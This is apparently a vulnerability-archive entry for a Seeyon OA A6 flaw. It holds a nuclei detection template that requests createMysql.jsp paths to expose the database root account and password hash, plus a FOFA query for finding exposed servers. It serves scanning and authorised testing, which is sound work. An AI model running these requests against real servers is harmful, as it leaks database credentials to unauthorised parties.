---
title: 'seeyon-createmysql-exposure: Seeyon OA A6 createMysql.jsp Database - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: Seeyon OA A6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-createmysql-exposure.yaml
biupoc_url: https://poc.biu.life/ti/K1OyKrz7YJpBqnOa8RIOYAa7wf4LNuqShxM2p125y85sVG9_TcriZyDbJd3Vi2fiPJmYcp1VNqMs1CZ0PS604rVfrU6R50io3RR0TMpNWhWvGYAeBZmY3nrmPPMmQ1k7uANyx8i9
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/seeyon_createmysql_exposure/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-createmysql-exposure.yaml
- https://s4e.io/tools/seeyon-oa-a6-createmysql-database-information-disclosure
- https://docs.escape.tech/documentation/platform/vulnerabilities/seeyon_createmysql_exposure/
- https://github.com/emadshanab/goby_poc5/blob/main/Seeyon_OA_A6__Disclosure_of_database_sensitive_information.json
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
---

# seeyon-createmysql-exposure: Seeyon OA A6 createMysql.jsp Database - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/K1OyKrz7YJpBqnOa8RIOYAa7wf4LNuqShxM2p125y85sVG9_TcriZyDbJd3Vi2fiPJmYcp1VNqMs1CZ0PS604rVfrU6R50io3RR0TMpNWhWvGYAeBZmY3nrmPPMmQ1k7uANyx8i9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Seeyon OA A6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon OA A6 has leaked sensitive database information. An attacker can obtain the database account and password MD5 by accessing a specific URL.

## PoC

```yaml
id: seeyon-createmysql-exposure

info:
  name: Seeyon OA A6 createMysql.jsp Database - Information Disclosure
  author: SleepingBag945
  severity: medium
  description: |
    Seeyon OA A6 has leaked sensitive database information. An attacker can obtain the database account and password MD5 by accessing a specific URL.
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/SeeyonController.java
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
  metadata:
    verified: true
    max-request: 2
    fofa-query: title="致远A8+协同管理软件.A6"
  tags: seeyon,oa,info-leak,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/yyoa/createMysql.jsp"
      - "{{BaseURL}}/yyoa/ext/createMysql.jsp"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "root</br>"

      - type: regex
        part: body
        regex:
          - "[*][0-zA-Z]{40}</br>"

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210094034a1562c003d7ab94bbfcca0be096932ae8e83e3efb8eeace32626ede4c3f0221009df16229867d44ef934a18171978072cf27d2c5b861e961f4e4306f54e26f0ca:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-createmysql-exposure-seeyon-oa-a6-createmysql-jsp-database-information-disclosure.yaml`](../../pocs/2025/2025_seeyon-createmysql-exposure-seeyon-oa-a6-createmysql-jsp-database-information-disclosure.yaml)


## 参考链接

- https://docs.escape.tech/documentation/reference/vulnerabilities/seeyon_createmysql_exposure/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-createmysql-exposure.yaml
- https://s4e.io/tools/seeyon-oa-a6-createmysql-database-information-disclosure
- https://docs.escape.tech/documentation/platform/vulnerabilities/seeyon_createmysql_exposure/
- https://github.com/emadshanab/goby_poc5/blob/main/Seeyon_OA_A6__Disclosure_of_database_sensitive_information.json
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20createMysql.jsp%20%E6%95%B0%E6%8D%AE%E5%BA%93%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
